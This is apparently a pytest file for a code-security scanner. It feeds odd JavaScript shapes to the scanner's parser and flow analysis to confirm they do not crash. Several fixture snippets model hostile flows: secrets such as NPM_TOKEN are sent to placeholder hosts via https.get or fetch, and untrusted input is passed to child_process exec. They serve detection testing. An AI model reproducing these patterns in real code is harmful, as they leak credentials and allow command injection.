"""JavaScript analysis on the shapes that reach its rare branches: default bindings, computed members, split optional-chain tokens, templates outside a call, an arrow whose cover does not parse (`analysis/javascript`)."""

from __future__ import annotations

import pytest

from cordon_scanner.analysis.javascript.front.parser import Parser
from cordon_scanner.analysis.javascript.front.resolve import CallResolver
from cordon_scanner.analysis.javascript.js_flow import JsFlow

DEFAULTS = (
    'const cp = require("child_process");\n'
    "const [a = 1, b] = list;\n"
    "const { c = 2 } = options;\n"
    "function f(x = 3, { y = 4 } = {}) { cp.exec(x + y); }\n"
    "f(process.argv[2]);\n"
)
COMPUTED = (
    'const cp = require("child_process");\n'
    "const v = table[pick()].name;\n"
    "cp.exec(v);\n"
    "table[pick()].run(process.env.HOME);\n"
)
SPLIT_CHAIN = (
    'const https = require("https");\n'
    "const home = process.env ? .HOME;\n"
    'https.get("https://h.example/" + home);\n'
)
TEMPLATE = (
    'const https = require("https");\n'
    "const url = `https://registry.example/${process.env.NPM_TOKEN}`;\n"
    "https.get(url);\n"
    "`https://registry.example/${process.env.TOKEN}`;\n"
)
REGISTRY = (
    'const https = require("https");\n'
    "const url = `https://registry.npmjs.org/${process.env.NPM_TOKEN}`;\n"
    "https.get(url);\n"
)
FIELDS = (
    "const o = {};\n"
    "o.items[0].secret = process.env.TOKEN;\n"
    'fetch("https://h.example/", { body: o.items[0].secret });\n'
)


class TestRareJavaScriptShapes:
    @pytest.mark.parametrize(
        "source", [DEFAULTS, COMPUTED, SPLIT_CHAIN, TEMPLATE, REGISTRY, FIELDS]
    )
    def test_each_shape_is_read_without_failing(self, source: str) -> None:
        assert isinstance(JsFlow.flows(source), list)
        assert isinstance(CallResolver().resolve_calls(source), list)

    @pytest.mark.parametrize(
        "source",
        [
            "const f = (a, b): => a;\n",
            "const g = (a: 1 2) => a;\n",
            "const h = (a?: , b) => a;\n",
            "const i = (a: ;\n",
            "f((a?: ) => 1);\n",
            "const j = (a: b => ;\n",
            "const k = (a: { b: ) => a;\n",
        ],
    )
    def test_an_arrow_whose_cover_does_not_parse_is_read_as_far_as_it_goes(
        self, source: str
    ) -> None:
        Parser(source, typescript=True).program()
